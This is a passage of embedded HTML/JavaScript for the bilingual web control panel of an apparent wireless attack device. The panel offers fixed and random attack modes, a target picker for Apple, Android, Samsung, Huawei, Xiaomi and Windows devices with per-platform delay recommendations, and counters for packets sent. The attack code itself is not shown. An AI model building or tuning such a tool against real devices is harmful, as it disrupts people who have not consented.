            "slider_label:{'en':'DELAY (ms)','zh':'延迟 (毫秒)'},"
            "btn_fixed:{'en':'▶ START FIXED','zh':'▶ 开始固定攻击'},"
            "btn_random:{'en':'🎲 START RANDOM','zh':'🎲 开始随机攻击'},"
            "btn_stop:{'en':'⏹ STOP','zh':'⏹ 停止'},"
            "btn_led:{'en':'💡 TOGGLE LED','zh':'💡 切换LED'},"
            "stat_packets:{'en':'PACKETS','zh':'数据包'},"
            "stat_errors:{'en':'ERRORS','zh':'错误'},"
            "stat_uptime:{'en':'UPTIME','zh':'运行时长'},"
            "rec_apple:{'en':'Fast random mode recommended','zh':'推荐快速随机模式'},"
            "rec_android:{'en':'Medium fixed delay recommended','zh':'推荐中等固定延迟'},"
            "rec_samsung:{'en':'Medium fixed delay recommended','zh':'推荐中等固定延迟'},"
            "rec_huawei:{'en':'Standard fixed delay','zh':'标准固定延迟'},"
            "rec_xiaomi:{'en':'Fast random mode for MIUI','zh':'MIUI推荐快速随机'},"
            "rec_windows:{'en':'Slower but stable for Windows','zh':'Windows推荐较慢但稳定'}"
        "};"
        
        // === 语言切换 ===
        "function toggleLang(){"
            "lang=lang==='en'?'zh':'en';"
            "document.querySelectorAll('[data-key]').forEach(el=>{"
                "const key=el.getAttribute('data-key');"
                "if(translations[key])el.textContent=translations[key][lang];"
            "});"
            "updateRecommendation(parseInt(document.getElementById('target-select').value));"
        "}"
        
        // === 平台切换（带自动延迟） ===
        "function setTarget(val){"
            "const config=platformConfig[val];"
            "if(!config)return;"
            
            // 发送到服务器
            "fetch('/set_target?val='+val);"
            
            // 自动设置推荐延迟
            "const slider=document.getElementById('delay-slider');"
            "slider.value=config.delay;"
            "onSliderChange(config.delay);"
            "sendDelay(config.delay);"
            
            // 更新推荐提示
            "updateRecommendation(val);"
            
            // 视觉反馈
            "const rec=document.getElementById('recommendation');"
            "rec.style.borderLeftColor=config.color;"
            "rec.style.background='rgba('+hexToRgb(config.color)+',0.2)';"
        "}"
        
        // === 更新推荐提示 ===
        "function updateRecommendation(targetVal){"
            "const config=platformConfig[targetVal];"
            "if(!config)return;"
            
            "const recText=document.getElementById('rec-text');"
            "const recBadge=document.getElementById('rec-badge');"
            
            "const recKeys={'0':'rec_apple','1':'rec_android','2':'rec_samsung',"
                           "'3':'rec_huawei','4':'rec_xiaomi','5':'rec_windows'};"
            
            "const key=recKeys[targetVal];"
            "if(translations[key]){"
                "recText.textContent=translations[key][lang];"
            "}"
            
            "recBadge.textContent=config.range;"
        "}"
        
        // === 延迟控制 ===
        "function sendDelay(val){"
            "fetch('/set_delay?val='+val);"
        "}"
        
        "function onSliderChange(val){"
            "document.getElementById('delay-val').textContent=val;"
            
            // 动态颜色（绿色=快，黄色=中，红色=慢）
            "const valNum=parseInt(val);"
            "let color='#00ff00';"
            "if(valNum>150)color='#ffaa00';"
            "if(valNum>300)color='#ff6b6b';"
            "document.getElementById('delay-val').style.color=color;"
        "}"
        
        // === LED控制 ===
        "function toggleLED(){"
            "fetch('/toggle_led');"
        "}"
        
        // === 攻击控制 ===
        "function startFixed(){"
            "fetch('/start_fixed').then(updateStatus);"
            "startUptime();"
        "}"
        
        "function startRandom(){"
            "fetch('/start_rnd').then(updateStatus);"
            "startUptime();"
        "}"
        
        "function stopAttack(){"
            "fetch('/off').then(updateStatus);"
            "stopUptime();"
        "}"
        
        // === 运行时长计时 ===
        "function startUptime(){"
            "if(uptimeInterval)return;"
            "startTime=Date.now();"
            "uptimeInterval=setInterval(()=>{"
                "const elapsed=Math.floor((Date.now()-startTime)/1000);"
                "const mins=Math.floor(elapsed/60);"
                "const secs=elapsed%60;"
                "document.getElementById('uptime').textContent="
                    "String(mins).padStart(2,'0')+':'+String(secs).padStart(2,'0');"
            "},1000);"
        "}"
        
        "function stopUptime(){"
            "if(uptimeInterval){"
                "clearInterval(uptimeInterval);"
                "uptimeInterval=null;"
                "document.getElementById('uptime').textContent='00:00';"
            "}"
        "}"
        
        // === 状态更新 ===
        "function updateStatus(){"
            "fetch('/status').then(r=>r.json()).then(data=>{"
                "const badge=document.getElementById('status-badge');"
                "const txt=document.getElementById('status-text');"
                
                // 更新状态显示
                "if(data.active){"
                    "badge.className=data.rnd?'active-rnd':'active-fixed';"
                    "txt.textContent=data.rnd?"
                        "translations.st_attacking_random[lang]:"
                        "translations.st_attacking_fixed[lang];"
                    "if(!uptimeInterval)startUptime();"
                "}else{"
                    "badge.className='standby';"
                    "txt.textContent=translations.st_standby[lang];"
                    "stopUptime();"
                "}"
                
                // 更新统计
                "document.getElementById('packets').textContent=formatNumber(data.packets||0);"
                "document.getElementById('errors').textContent=data.errors||0;"
                
                // 更新控件
                "document.getElementById('target-select').value=data.target||0;"
                "onSliderChange(data.delay||150);"
                "updateRecommendation(data.target||0);"
            "}).catch(err=>console.error('Status update failed:',err));"
        "}"
        
        // === 工具函数 ===
        "function formatNumber(num){"
            "if(num>=1000000)return(num/1000000).toFixed(1)+'M';"
            "if(num>=1000)return(num/1000).toFixed(1)+'K';"
            "return num.toString();"
        "}"
        
        "function hexToRgb(hex){"
            "const result=/^#?([a-f\\d]{2})([a-f\\d]{2})([a-f\\d]{2})$/i.exec(hex);"
            "return result?"
                "parseInt(result[1],16)+','+parseInt(result[2],16)+','+parseInt(result[3],16):"
                "'0,0,0';"
        "}"
        
        // === 初始化 ===
        "updateStatus();"
        "setInterval(updateStatus,2000);"
        
        // 初始化推荐提示
        "updateRecommendation(0);"
    "</script>"
"</body>"
"</html>";